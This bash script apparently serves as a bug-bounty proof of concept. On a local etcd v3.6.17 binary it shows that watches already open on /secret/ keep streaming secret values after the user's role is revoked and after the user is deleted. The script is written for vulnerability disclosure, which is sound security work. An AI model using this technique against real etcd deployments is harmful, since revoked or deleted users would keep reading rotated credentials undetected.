#!/usr/bin/env bash
# H3 release proof on OFFICIAL etcd v3.6.17 binary: established watches keep
# streaming after role revocation AND after user deletion.
B=~/workspace/bug-bounty/sorona-etcd/release-proof/etcd-v3.6.17-linux-amd64
E="$B/etcdctl --endpoints=127.0.0.1:2379 --command-timeout=30s --dial-timeout=10s"
ROOT="$E --user root:rootpass123"
W=/tmp/frank-watch-release.log
W2=/tmp/eve-watch-release.log
p() { echo; echo "### $1"; sleep 2; }

$B/etcd --version | head -2
p "SETUP (done just before this take): auth ENABLED, role secret-ro = READ on /secret/, /secret/api-key = TOPSECRET-VALUE"
$ROOT auth status 2>/dev/null | grep -v '"level"'
p "PART 1 - ROLE REVOCATION: user frank holds ONLY role secret-ro"
$ROOT user add frank --new-user-password frankpass123 2>/dev/null | tail -1
$ROOT user grant-role frank secret-ro 2>/dev/null | tail -1
sleep 1
FRANK="$E --user frank:frankpass123"
echo "-- CONTROL: frank reads the secret (legitimate):"
$FRANK get /secret/api-key 2>/dev/null
: > "$W"
$FRANK watch --prefix /secret/ > "$W" 2>&1 &
sleep 4
$ROOT put /secret/plain while-frank-is-authorized >/dev/null 2>&1
sleep 3
echo "-- frank's watch received the authorized write:"; grep -A2 PUT "$W" | head -4
p "ADMIN REVOKES frank's role (offboarding)"
$ROOT user revoke-role frank secret-ro 2>/dev/null | tail -1
sleep 2
echo "-- CONTROL: frank's fresh read is now DENIED:"
$FRANK get /secret/api-key 2>&1 | grep -v '"level"' | tail -1
p "Admin rotates BOTH secrets"
$ROOT put /secret/api-key ROTATED-AFTER-REVOKE >/dev/null 2>&1
$ROOT put /secret/plain rotated-after-revoke >/dev/null 2>&1
sleep 3
echo "-- RESULT: frank's still-open watch received BOTH post-revocation values:"
grep -A2 PUT "$W" | tail -6
kill %1 2>/dev/null
p "PART 2 - USER DELETION: user eve holds role secret-ro and opens a watch"
$ROOT user add eve --new-user-password evepass123 2>/dev/null | tail -1
$ROOT user grant-role eve secret-ro 2>/dev/null | tail -1
EVE="$E --user eve:evepass123"
: > "$W2"
$EVE watch --prefix /secret/ > "$W2" 2>&1 &
sleep 4
$ROOT put /secret/plain eve-pre-delete >/dev/null 2>&1
sleep 3
p "ADMIN DELETES user eve entirely"
$ROOT user delete eve 2>/dev/null | tail -1
$ROOT put /secret/plain POST-DELETE-VALUE >/dev/null 2>&1
$ROOT put /secret/api-key POST-DELETE-SECRET >/dev/null 2>&1
sleep 3
echo "-- RESULT: the DELETED user's watch received BOTH post-deletion values:"
grep -A2 PUT "$W2" | tail -6
kill %1 2>/dev/null
p "VERDICT: on the official v3.6.17 release binary, revocation and deletion never close an established watch - authorization is checked only at watch creation"
